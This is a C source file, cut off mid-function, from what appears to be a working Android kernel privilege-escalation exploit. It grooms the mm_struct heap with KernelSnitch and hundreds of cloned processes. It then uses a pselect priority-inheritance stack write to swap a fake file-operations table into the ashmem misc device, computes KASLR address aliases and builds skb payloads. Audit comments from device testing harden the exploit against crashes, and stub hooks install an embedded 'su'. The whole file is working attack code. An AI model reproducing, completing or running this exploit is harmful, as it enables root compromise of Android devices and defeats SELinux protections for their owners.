#include "common.h"
#include "kernelsnitch/kernelsnitch.h"

/* AUDIT R42: round-42 cross-module shared globals (declared in common.h). */
atomic_int route_abort_flag = 0;
int reclaim_skb_sent_count = 0;
int g_fake_fops_fd = -1;

static struct kernelsnitch_shared_state *ks;
static size_t mm_objs_per_slab;
static unsigned char *skb_buf;
static int reclaim_sv[2] = {-1, -1};
static struct mm_ctx prepare_ctx;
static struct mm_ctx spray_ctx;
static struct mm_ctx pre_ctx;
static struct mm_ctx post_ctx;
static pid_t child_leak = -1;

uintptr_t page_base;
uintptr_t fake_lock;
uintptr_t fake_w0;
uintptr_t fake_task;
uintptr_t fake_parent;
uintptr_t fake_right;
uintptr_t fake_left;
uintptr_t fake_fops;
uintptr_t binwrite_target;
char ashmem_path[256] = "/dev/ashmem";

/* Constrained write via pselect PI-walk stack overwrite.
 * mode=1: left-write *target = value|color (live use: *ashmem_misc.fops =
 *         fake_fops — the FOPS hijack; FOPS_PI_ONLY also targets boot_id)
 */
int pselect_custom_write;
uintptr_t pselect_custom_target;
uintptr_t pselect_custom_value;
int pselect_child_node;

void set_pselect_write_mode(uintptr_t target, uintptr_t value, int mode) {
  pselect_custom_target = target;
  pselect_custom_value = value;
  pselect_custom_write = mode;
}

void clear_pselect_write(void) {
  pselect_custom_write = 0;
  pselect_custom_target = 0;
  pselect_custom_value = 0;
  pselect_child_node = 0;
}

int pselect_custom_write_enabled(void) {
  return pselect_custom_write != 0;
}

void setup_kernelsnitch(void) {
  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  ks = kernelsnitch_setup(
      MM_STRUCT_SZ, MM_ORDER, cpu_count, KSNITCH_COLLISIONS, 0, 0);
}

int kernelsnitch_collisions_ready(void) {
  if (!ks) return 0; /* AUDIT R42 */
  return kernelsnitch_found_collisions(ks);
}

void run_kernelsnitch_bruteforce(void) {
  if (!ks) return; /* AUDIT R42 */
  kernelsnitch_bruteforce(ks);
}

uintptr_t cleanup_kernelsnitch(void) {
  if (!ks) return (uintptr_t)-1; /* AUDIT R42 */
  uintptr_t leaked = kernelsnitch_cleanup(ks);
  ks = NULL;
  return leaked;
}

__attribute__((weak))
int install_embedded_su(pid_t *daemon_pid) {
  if (daemon_pid) {
    *daemon_pid = -1;
  }
  errno = ENOSYS;
  return 0;
}

__attribute__((weak))
int install_embedded_wallpaper(void) {
  errno = ENOSYS;
  return 0;
}

void read_first_line(const char *path, char *buf, size_t len) {
  if (!len) {
    return;
  }
  snprintf(buf, len, "unreadable");
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  ssize_t n = read(fd, buf, len - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    errno = saved_errno;
    snprintf(buf, len, "unreadable");
    return;
  }
  buf[n] = 0;
  buf[strcspn(buf, "\r\n")] = 0;
}

void log_startup_context(void) {
  char attr[256];
  char enforce[32];
  char status[4096];
  char limits[160] = "NoNewPrivs=? Seccomp=? Seccomp_filters=?";
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, status, sizeof(status) - 1);
    close(fd);
    if (n > 0) {
      status[n] = 0;
      const char *names[] = {"NoNewPrivs:", "Seccomp:", "Seccomp_filters:"};
      char values[3][32] = {"?", "?", "?"};
      for (size_t i = 0; i < 3; i++) {
        char *p = strstr(status, names[i]);
        if (p) {
          p += strlen(names[i]);
          while (*p == '\t' || *p == ' ') {
            p++;
          }
          size_t len = strcspn(p, "\r\n");
          if (len >= sizeof(values[i])) {
            len = sizeof(values[i]) - 1;
          }
          memcpy(values[i], p, len);
          values[i][len] = 0;
        }
      }
      snprintf(limits, sizeof(limits), "NoNewPrivs=%s Seccomp=%s "
               "Seccomp_filters=%s", values[0], values[1], values[2]);
    }
  }
  pr_info("startup context pid=%d uid=%u euid=%u gid=%u egid=%u attr=%s enforce=%s\n",
             getpid(), getuid(), geteuid(), getgid(), getegid(), attr,
             enforce);
  pr_info("startup limits pid=%d %s\n", getpid(), limits);
  pr_info("build config pid=%d label=%s slide=pselect main=pselect\n",
             getpid(), BUILD_VARIANT_LABEL);
  pr_info("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
             "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
             "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
             getpid(), (unsigned long long)P0_PHYS_OFFSET,
             (unsigned long long)P0_KERNEL_PHYS_LOAD,
             (unsigned long long)P0_KERNEL_PHYS_DELTA,
             (unsigned long long)SLIDE_NFULNL_LOGGER,
             (unsigned long long)SLIDE_RANDOM_BOOT_ID_DATA,
             (unsigned long long)SLIDE_INIT_TASK,
             (unsigned long long)SLIDE_ROOT_TASK_GROUP,
             (unsigned long long)SLIDE_SYSCTL_BOOTID);
}

void log_slide_child_context(void) {
  char attr[256];
  char enforce[32];
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  pr_info("slide child context route=%s pid=%d uid=%u euid=%u gid=%u "
             "egid=%u attr=%s enforce=%s\n",
             "pselect", getpid(), getuid(), geteuid(), getgid(), getegid(),
             attr, enforce);
}

void disable_rseq_for_thread(void) {
  return;
}

long futex_op(uint32_t *uaddr, int op, uint32_t val,
              const struct timespec *timeout, uint32_t *uaddr2,
              uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

long sched_setattr_tid(int tid, int nice_value) {
  struct local_sched_attr attr;
  /*
   * a.so sched_setattr_tid (0x17174): hardcodes size=48, policy=SCHED_BATCH(3),
   * nice=arg1; syscall(__NR_sched_setattr=274). Live PKJ110: errno=0.
   * Use exact 48 — do not trust sizeof if headers grow (util_min/max).
   */
  memset(&attr, 0, sizeof(attr));
  attr.size = 48;
  attr.sched_policy = 3; /* SCHED_BATCH — match a.so rodata, not only macro */
  attr.sched_nice = nice_value;
  errno = 0;
  long ret = syscall(SYS_sched_setattr, tid, &attr, 0);
  if (ret != 0 && errno == EINVAL) {
    memset(&attr, 0, sizeof(attr));
    attr.size = 48;
    attr.sched_policy = SCHED_NORMAL;
    attr.sched_nice = nice_value;
    errno = 0;
    ret = syscall(SYS_sched_setattr, tid, &attr, 0);
  }
  return ret;
}

int try_cache_ashmem_path(const char *path) {
  int fd = open(path, O_RDWR | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }

  close(fd);
  snprintf(ashmem_path, sizeof(ashmem_path), "%s", path);
  return 1;
}

int same_rdev_path(const char *path, dev_t rdev) {
  struct stat st;
  if (stat(path, &st) != 0) {
    return 0;
  }
  return S_ISCHR(st.st_mode) && st.st_rdev == rdev;
}

void init_ashmem_path(void) {
  char boot_id[128];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, boot_id, sizeof(boot_id) - 1);
    close(fd);
    if (n > 0) {
      boot_id[n] = 0;
      boot_id[strcspn(boot_id, "\r\n")] = 0;

      char path[256];
      snprintf(path, sizeof(path), "/dev/ashmem%s", boot_id);
      if (try_cache_ashmem_path(path)) {
        return;
      }
    }
  }

  struct stat base;
  int have_base = stat("/dev/ashmem", &base) == 0;
  have_base = have_base && S_ISCHR(base.st_mode);
  DIR *dir = opendir("/dev");
  if (dir && have_base) {
    struct dirent *de;
    while ((de = readdir(dir)) != NULL) {
      if (strncmp(de->d_name, "ashmem", 6) != 0 ||
          strcmp(de->d_name, "ashmem") == 0) {
        continue;
      }

      char path[256];
      snprintf(path, sizeof(path), "/dev/%s", de->d_name);
      if (same_rdev_path(path, base.st_rdev) &&
          try_cache_ashmem_path(path)) {
        closedir(dir);
        return;
      }
    }
  }
  if (dir) {
    closedir(dir);
  }
}

/*
 * AUDIT C-2/C-3 (round 2, 2026-12-05): this used to be
 *   return SYSCHK(open(ashmem_path, ...));
 * SYSCHK expands to pr_error() -> exit(-1) on -1, so the function could never
 * return a negative fd. That silently killed TWO recovery paths that explicitly
 * test for fd < 0:
 *   fops.c:973  `if (fd < 0) { cfi_dirty_seen = 1; ... }`   (50-iteration retry)
 *   main.c:548  `if (rfd >= 0) { restore } else { park }`   (dead else)
 * Both are on the "the kernel is pointing at our page, fix it" path, where
 * exiting is exactly what must not happen. Report the failure; let the caller
 * decide (they park).
 */
int open_ashmem_device(void) {
  int fd = open(ashmem_path, O_RDWR | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("open_ashmem_device: open(%s) errno=%d\n", ashmem_path, errno);
  }
  return fd;
}

uintptr_t p0_data_alias(uintptr_t image_addr) {
  uintptr_t off = image_addr - KIMAGE_TEXT_BASE;
  uintptr_t phys = P0_KERNEL_PHYS_LOAD + off;
  return ((phys - P0_PHYS_OFFSET) | P0_PAGE_OFFSET);
}

uintptr_t p0_alias_image_offset(uintptr_t data_alias) {
  return (data_alias - P0_PAGE_OFFSET) - P0_KERNEL_PHYS_DELTA;
}

/*
 * KIMAGE chain probe (research): after GhostLock P0 write-confirm without
 * text entropy, log static p0 addresses that *would* yield KIMAGE if an
 * arb-R existed (leak_kernel_base math). Does NOT set kaslr_done.
 * GhostLock alone cannot read these slots — only write attacker-chosen values.
 */
void kimage_chain_probe(void) {
  uintptr_t fops = p0_data_alias(ASHMEM_FOPS);
  uintptr_t open_slot = fops + FOPS_OPEN_OFF;
  uintptr_t ioctl_slot = fops + FOPS_IOCTL_OFF;
  uintptr_t misc = p0_data_alias(ASHMEM_MISC_FOPS);
  uintptr_t selinux = p0_data_alias(SELINUX_ENFORCING);
  /* Use dprintf+fsync: pr_* may be lost if constructor exits immediately. */
  dprintf(STDERR_FILENO,
          "[*] kimage_chain_probe kaslr_done=%d base=%016zx slide=%016zx\n",
          kaslr_done, kaslr_base, kaslr_slide);
  dprintf(STDERR_FILENO,
          "[*] kimage_chain_probe p0 ashmem_fops=%016zx open_slot=%016zx "
          "ioctl_slot=%016zx misc_fops=%016zx selinux_state=%016zx\n",
          fops, open_slot, ioctl_slot, misc, selinux);
  dprintf(STDERR_FILENO,
          "[*] kimage_chain_probe recipe: arb-R then "
          "kaslr_base=read64(open_slot)-ASHMEM_OPEN_OFF; "
          "GhostLock cannot supply that read; no false kaslr_done\n");
  fsync(STDERR_FILENO);
}

uintptr_t data_addr(uintptr_t image_addr) {
  /*
   * Image .data/.bss physmap alias (Android arm64).
   * Research: Project Zero "Defeating KASLR by Doing Nothing"; Nebula GhostLock
   * writeup (KASLR is separate; GhostLock is constrained write).
   * page_base is KernelSnitch mm_struct heap — MUST NOT be used as image base.
   * p0_data_alias: phys = PHYS_LOAD + (image - KIMAGE); va = (phys - PHYS_OFFSET) | P0.
   */
  return p0_data_alias(image_addr);
}

uintptr_t kaslr_image_addr(uintptr_t image_addr) {
  if (!kaslr_done) {
    return image_addr;
  }
  return kaslr_base + (image_addr - KIMAGE_TEXT_BASE);
}

uintptr_t text_addr(uintptr_t image_addr) {
  return kaslr_image_addr(image_addr);
}

uintptr_t slide_canon_addr(uintptr_t data_alias) {
  return kaslr_base + p0_alias_image_offset(data_alias);
}

uintptr_t canon_addr(uintptr_t image_addr) {
  return text_addr(image_addr);
}

void put64(unsigned char *p, size_t off, uint64_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put32(unsigned char *p, size_t off, uint32_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put_fake_fops_table(unsigned char *p, size_t off) {
  /*
   * ALWAYS leaf-safe first 24 bytes (owner/llseek/read = 0).
   * Device fact: if fake_fops is used as rb parent/right during PI walk,
   * non-zero +8 (llseek) is walked as rb_node.right → panic.
   * configfs uses read_iter/write_iter @ +0x20/+0x28 — safe after leaf head.
   * llseek filled later by repair_fake_fops_llseek() after hijack if needed.
   */
  put64(p, off + FOPS_OWNER_OFF, 0);
  put64(p, off + FOPS_LLSEEK_OFF, 0);
  put64(p, off + FOPS_READ_OFF, 0);
  put64(p, off + FOPS_WRITE_OFF, 0);

  /*
   * Handlers only when kaslr_done. Leaf head stays 0 always.
   * Do NOT zero handlers just because pselect_custom_write is set:
   * ASO stack left-write uses custom mode=1 but still needs filled
   * handlers for try_cfi_stage after the PI route.
   * rb_node only covers first 24B — slots at +0x20+ are not walked.
   */
  if (!kaslr_done) {
    put64(p, off + FOPS_READ_ITER_OFF, 0);
    put64(p, off + FOPS_WRITE_ITER_OFF, 0);
    put64(p, off + FOPS_IOCTL_OFF, 0);
    put64(p, off + FOPS_COMPAT_IOCTL_OFF, 0);
    put64(p, off + FOPS_MMAP_OFF, 0);
    put64(p, off + FOPS_OPEN_OFF, 0);
    put64(p, off + FOPS_RELEASE_OFF, 0);
    put64(p, off + FOPS_SPLICE_READ_OFF, 0);
    put64(p, off + FOPS_SHOW_FDINFO_OFF, 0);
    return;
  }

  put64(p, off + FOPS_READ_ITER_OFF, text_addr(CONFIGFS_READ_ITER));
  put64(p, off + FOPS_WRITE_ITER_OFF, text_addr(CONFIGFS_BIN_WRITE_ITER));
  put64(p, off + FOPS_IOCTL_OFF, text_addr(ASHMEM_IOCTL));
  put64(p, off + FOPS_COMPAT_IOCTL_OFF, text_addr(ASHMEM_COMPAT_IOCTL));
  put64(p, off + FOPS_MMAP_OFF, text_addr(ASHMEM_MMAP));
  put64(p, off + FOPS_OPEN_OFF, text_addr(ASHMEM_OPEN));
  put64(p, off + FOPS_RELEASE_OFF, text_addr(ASHMEM_RELEASE));
  put64(p, off + FOPS_SPLICE_READ_OFF, text_addr(COPY_SPLICE_READ));
  put64(p, off + FOPS_SHOW_FDINFO_OFF, text_addr(ASHMEM_SHOW_FDINFO));
}

int try_put_blob_no_zeros(int fd, const unsigned char *blob, size_t len) {
  char name[ASHMEM_NAME_LEN];
  if (len >= ASHMEM_NAME_LEN) {
    /*
     * AUDIT A-21 (round 25, 2026-12-12): was pr_error() = exit(-1). This is
     * inside the configfs arb-write primitive (configfs_write_once /
     * configfs_read_once both call it), which runs while *ashmem_misc.fops is
     * the fake table — exiting here is the documented PANIC_ON_OOPS path.
     * The `return -1` immediately below proves the intent was "report
     * failure", not "die"; pr_error made it unreachable.
     */
    pr_warning("try_put_blob_no_zeros: len=%zu exceeds ASHMEM_NAME_LEN=%d — "
               "reporting failure (不 exit)\n",
               len, ASHMEM_NAME_LEN);
    fsync(STDERR_FILENO);
    return -1;
  }
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < len; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[len] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}

int try_put_blob_zero_at(int fd, const unsigned char *blob, size_t pos) {
  char name[ASHMEM_NAME_LEN];
  if (pos >= ASHMEM_NAME_LEN) {
    /* AUDIT A-21: same reasoning as try_put_blob_no_zeros above. */
    pr_warning("try_put_blob_zero_at: pos=%zu exceeds ASHMEM_NAME_LEN=%d — "
               "reporting failure (不 exit)\n",
               pos, ASHMEM_NAME_LEN);
    fsync(STDERR_FILENO);
    return -1;
  }
  memset(name, 0x41, sizeof(name));

  for (size_t i = 0; i < pos; i++) {
    name[i] = blob[i] ? blob[i] : 1;
  }
  name[pos] = 0;
  return ioctl(fd, ASHMEM_SET_NAME, name);
}

int try_set_ashmem_name_blob(int fd, const unsigned char *blob, size_t len) {
  if (try_put_blob_no_zeros(fd, blob, len) != 0) {
    return -1;
  }

  for (size_t i = len; i > 0; i--) {
    if (blob[i - 1] == 0 &&
        try_put_blob_zero_at(fd, blob, i - 1) != 0) {
      return -1;
    }
  }
  return 0;
}

pid_t clone_child(void) {
  /*
   * AUDIT A-22 (round 25, 2026-12-12): the parent-side clone() was SYSCHK(),
   * i.e. pr_error() -> exit(-1). clone_child() is called from
   * prepare_kernel_page()/prepare_ctxs(), which fops.c reaches on the RETRY
   * path inside the fake-fops window, so an EAGAIN (realistic: the groom
   * already owns hundreds of processes) exited with the kernel pointing at the
   * sprayed page. clone_leak_child() below was converted for exactly this
   * reason (AUDIT P-5); this one was missed. Return -1 and let the callers,
   * which already treat a non-positive pid as failure, handle it.
   */
  pid_t child =
      (pid_t)syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0);
  if (child < 0) {
    pr_warning("clone_child: clone failed errno=%d — reporting failure\n",
               errno);
    fsync(STDERR_FILENO);
    return -1;
  }
  if (child == 0) {
    /*
     * AUDIT H-3 (round 30): the crash guard was armed in the parent before the
     * slide pselect, and this helper child inherits it across clone(). This
     * child exists only to own a sprayed process; it never writes or reads the
     * ashmem fops table, so parking it forever on SIGTERM/SIGSEGV would leak a
     * process and defeat the launcher's timeout. Disarm in the child: it may
     * die by signal like a normal process. (Only g_guard_armed=0; no exit()/
     * SYSCHK is added here.)
     */
    disarm_kernel_dirty_guard();
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(0);
    }
    pin_to_core(CORE);
    for (;;) {
      pause();
    }
  }
  return child;
}

pid_t clone_leak_child(void) {
  /*
   * AUDIT P-5 (round 4, 2026-12-12): was SYSCHK(syscall(SYS_clone, ...)),
   * i.e. an implicit pr_error() -> exit. This is reached from the pipe-page
   * CHILD, inside the fake-fops window, so a clone() failure (EAGAIN on
   * /proc/sys/kernel/threads-max under load — realistic, the exploit already
   * owns dozens of threads) must NOT kill the process.
   */
  pid_t child = (pid_t)syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0);
  if (child < 0) {
    pr_warning("clone_leak_child: clone() failed errno=%d\n", errno);
    fsync(STDERR_FILENO);
    return -1;
  }
  if (child == 0) {
    /*
     * AUDIT H-3 (round 30): inherits the armed guard from the parent. This
     * short-lived child only reads collision information and exits; it never
     * touches the ashmem fops table, so disarm so a SIGTERM/SIGSEGV kills it
     * promptly instead of parking forever. It exits with _exit() below.
     */
    disarm_kernel_dirty_guard();
    kernelsnitch_find_collisions(ks);
    /* _exit, not exit: forked child, must not run the parent's atexit
     * handlers or flush inherited stdio buffers. */
    _exit(0);
  }
  return child;
}

int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  /*
   * AUDIT P-5 (round 4, 2026-12-12): was SYSCHK(open(...)) — an implicit
   * pr_error() -> exit. Called from the pipe-page CHILD, where a fatal exit
   * kills the groom while the parent still holds a fake *ashmem_misc.fops,
   * and from prepare_ctxs() during setup. Return -1; callers cope:
   * close_ctx_memfds() only closes fds > 0, and pipe.c's child reports it.
   */
  if (child <= 0) { /* AUDIT R42: invalid child pid (clone failed). */
    errno = ESRCH;
    return -1;
  }
  /* AUDIT R42: O_CLOEXEC so memfds never leak into exec'd processes. */
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("open_memfd: open(%s) failed errno=%d\n", path, errno);
    fsync(STDERR_FILENO);
  }
  return fd;
}

void kill_child(pid_t child) {
  if (child <= 0) {
    return;
  }
  /*
   * AUDIT P-8 / M-10 (round 4, 2026-12-12): was
   *   SYSCHK(kill(child, SIGKILL)); SYSCHK(waitpid(child, NULL, 0));
   * Both exit(-1) on failure, and both failures are ordinary races:
   * kill() returns ESRCH when the child already exited (PR_SET_PDEATHSIG plus
   * the child's own _exit(0) make that the common case), and waitpid()
   * returns ECHILD/EINTR for the same reason. This helper runs dozens of times
   * per groom, from the pipe CHILD too, so a lost race must not abort the run.
   */
  if (kill(child, SIGKILL) != 0 && errno != ESRCH) {
    pr_warning("kill_child: kill(%d) failed errno=%d\n", (int)child, errno);
    fsync(STDERR_FILENO);
  }
  while (waitpid(child, NULL, 0) < 0) {
    if (errno == EINTR) {
      continue;
    }
    break; /* ECHILD: already reaped (or never our child) */
  }
}

void close_reclaim_sockets(void) {
  for (int i = 0; i < 2; i++) {
    if (reclaim_sv[i] >= 0) {
      close(reclaim_sv[i]);
      reclaim_sv[i] = -1;
    }
  }
}

void close_ctx_memfds(struct mm_ctx *ctx) {
  if (!ctx || !ctx->memfds) return; /* AUDIT R42 */
  for (size_t i = 0; i < ctx->mm_cnt; i++) {
    if (ctx->memfds[i] > 0) {
      close(ctx->memfds[i]);
      ctx->memfds[i] = -1;
    }
  }
}

void free_ctx_storage(struct mm_ctx *ctx) {
  free(ctx->childs);
  free(ctx->memfds);
  ctx->childs = NULL;
  ctx->memfds = NULL;
  ctx->mm_cnt = 0;
}

/* AUDIT R42: unified cleanup for prepare_kernel_page failure paths and
 * cleanup_page_prepare_state(). Frees child processes (never leaving up to
 * ~700 paused processes behind), memfds, ctx arrays, skb_buf and KernelSnitch. */
static void prepare_page_state_cleanup(void) {
  struct mm_ctx *ctxs[4] = {&prepare_ctx, &spray_ctx, &pre_ctx, &post_ctx};
  for (int c = 0; c < 4; c++) {
    struct mm_ctx *ctx = ctxs[c];
    if (ctx->childs) {
      for (size_t i = 0; i < ctx->mm_cnt; i++) {
        if (ctx->childs[i] > 0) {
          kill_child(ctx->childs[i]);
          ctx->childs[i] = -1; /* AUDIT R42: clear pid to avoid reuse kill */
        }
      }
    }
  }
  if (child_leak > 0) {
    kill_child(child_leak);
    child_leak = -1;
  }
  for (int c = 0; c < 4; c++) {
    struct mm_ctx *ctx = ctxs[c];
    if (ctx->memfds) {
      for (size_t i = 0; i < ctx->mm_cnt; i++) {
        if (ctx->memfds[i] >= 0) {
          close(ctx->memfds[i]);
          ctx->memfds[i] = -1;
        }
      }
    }
    free_ctx_storage(ctx);
  }
  if (memfd_leak > 0) {
    close(memfd_leak);
    memfd_leak = -1;
  }
  free(skb_buf);
  skb_buf = NULL;
  if (ks != NULL) {
    kernelsnitch_cleanup(ks);
    ks = NULL;
  }
}

void cleanup_page_prepare_state(void) {
  prepare_page_state_cleanup();
}

int clone_memfd(void) {
  pid_t child = clone_child();
  /* AUDIT P-5 (round 4): open_memfd() can now return -1; do not hand a
   * negative fd to callers as if it were valid. */
  int fd = open_memfd(child);
  int saved_errno = errno; /* AUDIT R42: save errno before kill_child/waitpid */
  kill_child(child);
  errno = saved_errno;
  if (fd < 0) {
    pr_warning("clone_memfd: could not open /proc/%d/mem errno=%d\n",
               (int)child, saved_errno);
    fsync(STDERR_FILENO);
  }
  return fd;
}

/*
 * AUDIT P-7 (round 4, 2026-12-12): kernelsnitch/utils.h's pin_to_core() is
 * `static inline` and SYSCHK()s sched_setaffinity, so it inlines a
 * printf + exit(-1) into EVERY caller. That is acceptable during early setup,
 * but not inside the dirty window (prepare_kernel_page is reachable from
 * fops.c:311's retry), where an exit leaves *ashmem_misc.fops dangling.
 *
 * This variant reports and continues: CPU affinity is a latency optimisation
 * for the heap groom, not a correctness requirement.
 */
void pin_to_core_soft(size_t core) {
  if (core >= CPU_SETSIZE) return; /* AUDIT R42 */
  cpu_set_t cpuset;
  CPU_ZERO(&cpuset);
  CPU_SET(core, &cpuset);
  if (sched_setaffinity(0, sizeof(cpu_set_t), &cpuset) != 0) {
    pr_warning("pin_to_core_soft: sched_setaffinity(%zu) failed errno=%d — "
               "continuing unpinned\n", core, errno);
    fsync(STDERR_FILENO);
  }
}

/*
 * AUDIT P-11 (round 6, 2026-12-12): was `void prepare_ctxs(void)` with four
 * `pr_error(...); _exit(1);` pairs on calloc failure. prepare_kernel_page() is
 * reached from fops.c:311's retry INSIDE the fake-fops window (via
 * prepare_good_kernel_page), so an OOM there exited the process with
 * *ashmem_misc.fops still pointing at the sprayed page, skipping
 * try_cfi_stage()'s `fail:` restore and main.c's restore_real_fops_or_park().
 *
 * Return 0 on success / -1 on allocation failure. On failure, release whatever
 * THIS call allocated and leave the ctx pointers NULL with mm_cnt 0 so the
 * shared cleanup path (cleanup_page_prepare_state -> close_ctx_memfds /
 * free_ctx_storage) is a safe no-op: close_ctx_memfds() walks mm_cnt entries and
 * free_ctx_storage() frees NULL. Do not touch anything an earlier successful
 * call created, and do not close memfds here — none are opened yet at this
 * point, and close_ctx_memfds() owns that job.
 */
static void prepare_ctxs_fail(struct mm_ctx *ctx, const char *what) {
  pr_warning("prepare_ctxs: %s calloc OOM (%zu entries) — reporting failure so "
             "the caller can restore *ashmem_misc.fops\n", what, ctx->mm_cnt);
  fsync(STDERR_FILENO);
  free(ctx->childs);
  free(ctx->memfds);
  ctx->childs = NULL;
  ctx->memfds = NULL;
  ctx->mm_cnt = 0;
}

int prepare_ctxs(void) {
  /*
   * The custom write (stack left-write, mode=1) IS the live FOPS-hijack
   * path. It lands with a thinner heap setup than the old full-classic
   * spray (proven on device). prepare_slabs=6: cut clone/memfd cost vs
   * 8/12 without killing route rate; spray partials: 3 instead of
   * MM_PARTIALS(5). Full 32-slab setup kept for non-custom diagnostics.
   */
  int custom = pselect_custom_write_enabled();
  /* Cross-cache sizing (2026-12-27):
   * pre_ctx/post_ctx MUST each span multiple WHOLE mm_struct slabs and
   * straddle child_leak so that closing every pre/post/leak memfd empties
   * all 25 slots on child_leak's physical page regardless of slab boundary
   * alignment. 4 slabs (100 objects) on each side covers >=8 contiguous
   * slabs around child_leak. prepare_ctx provides >=10 slabs so the partial
   * anchor pass (3 per slab) and the post-target drain burst both have
   * ample whole-slab fuel. */
  (void)custom;
  size_t prepare_slabs = 16;
  prepare_ctx.mm_cnt = prepare_slabs * mm_objs_per_slab;
  prepare_ctx.childs = calloc(sizeof(pid_t), prepare_ctx.mm_cnt);
  prepare_ctx.memfds = calloc(sizeof(int), prepare_ctx.mm_cnt);
  if (!prepare_ctx.childs || !prepare_ctx.memfds) {
    prepare_ctxs_fail(&prepare_ctx, "prepare_ctx");
    return -1;
  }

  size_t spray_partials = 4;
  spray_ctx.mm_cnt = spray_partials * mm_objs_per_slab;
  spray_ctx.childs = calloc(sizeof(pid_t), spray_ctx.mm_cnt);
  spray_ctx.memfds = calloc(sizeof(int), spray_ctx.mm_cnt);
  if (!spray_ctx.childs || !spray_ctx.memfds) {
    prepare_ctxs_fail(&spray_ctx, "spray_ctx");
    free_ctx_storage(&prepare_ctx);
    return -1;
  }

  pre_ctx.mm_cnt = 4 * mm_objs_per_slab;
  if (pre_ctx.mm_cnt < 1) {
    pre_ctx.mm_cnt = 1;
  }
  pre_ctx.childs = calloc(sizeof(pid_t), pre_ctx.mm_cnt);
  pre_ctx.memfds = calloc(sizeof(int), pre_ctx.mm_cnt);
  if (!pre_ctx.childs || !pre_ctx.memfds) {
    prepare_ctxs_fail(&pre_ctx, "pre_ctx");
    free_ctx_storage(&spray_ctx);
    free_ctx_storage(&prepare_ctx);
    return -1;
  }

  post_ctx.mm_cnt = 4 * mm_objs_per_slab;
  if (post_ctx.mm_cnt < 1) {
    post_ctx.mm_cnt = 1;
  }
  post_ctx.childs = calloc(sizeof(pid_t), post_ctx.mm_cnt);
  post_ctx.memfds = calloc(sizeof(int), post_ctx.mm_cnt);
  if (!post_ctx.childs || !post_ctx.memfds) {
    prepare_ctxs_fail(&post_ctx, "post_ctx");
    free_ctx_storage(&pre_ctx);
    free_ctx_storage(&spray_ctx);
    free_ctx_storage(&prepare_ctx);
    return -1;
  }
  /* AUDIT R42: initialize every slot to -1 so >=0 close guards are exact. */
  struct mm_ctx *ctxs[4] = {&prepare_ctx, &spray_ctx, &pre_ctx, &post_ctx};
  for (int c = 0; c < 4; c++) {
    for (size_t i = 0; i < ctxs[c]->mm_cnt; i++) {
      ctxs[c]->childs[i] = -1;
      ctxs[c]->memfds[i] = -1;
    }
  }
  return 0;
}

int prepare_skb_payload(uintptr_t base, int payload_mode) {
  memset(skb_buf, 0, SKB_SEND_SIZE);

  uintptr_t payload_base = base + SKB_DATA_DELTA;

  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  fake_fops = payload_base + FOPS_TABLE_OFF;
  if (payload_mode == PAGE_PAYLOAD_FOPS) {
    if (pselect_custom_write) {
      /*
       * Custom stack write: stack.tree.parent = target-8 (armed in
       * prepare_pselect_fdsets). Page stays leaf-safe: fake_right=0,
       * fake_left=0. Do NOT fill fake_parent with misc.fops-8 here —
       * page parent-store panics (walks real ashmem_fops as rb).
       */
      fake_right = 0;
      fake_left = 0;
      fake_parent = pselect_custom_target - 8;
    } else {
      /*
       * DEPRECATED on PKJ110: page parent-store with parent=misc.fops-8
       * panics (walks real ashmem_fops as rb). ASO/FOPS_PI use stack
       * mode=1 left-write instead; page only supplies fake_task/lock/fops.
       */
      fake_parent = 0;
      fake_right = fake_fops;
      fake_left = 0;
    }
    binwrite_target = payload_base + SCRATCH_OFF;
  } else {
    /*
     * SLIDE payload: do NOT leave fake_parent=misc.fops-8 (misleading logs
     * and accidental use). Write topology is loggers→boot_id via write_*.
     */
    fake_parent = 0;
    fake_right = 0;
    fake_left = 0;
    binwrite_target = payload_base + FOPS_OFF + 0x700;
  }

  uintptr_t write_pc = fake_parent;
  uintptr_t write_right = fake_right;
  uintptr_t write_left = fake_left;
  uint64_t waiter_task = SLIDE_INIT_TASK;
  uint64_t task_group = SLIDE_ROOT_TASK_GROUP;
  uint64_t pi_top_task = SLIDE_INIT_TASK;
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    /*
     * a.so prepare_skb mode=1: profile+0x140=loggers, +0x148=bootid_data → p0.
     * Default match that (not nfulnl×sysctl). Env can override for matrix.
     */
    write_pc = SLIDE_LOGGERS_0_1;
    write_left = SLIDE_BOOTID_DATA;
    {
      char *sp = getenv("GHOSTLOCK_SLIDE_PARENT");
      if (sp && (sp[0] == 'n' || sp[0] == 'N')) {
        write_pc = SLIDE_NFULNL_LOGGER;
      } else if (sp && (sp[0] == 'l' || sp[0] == 'L')) {
        write_pc = SLIDE_LOGGERS_0_1;
      }
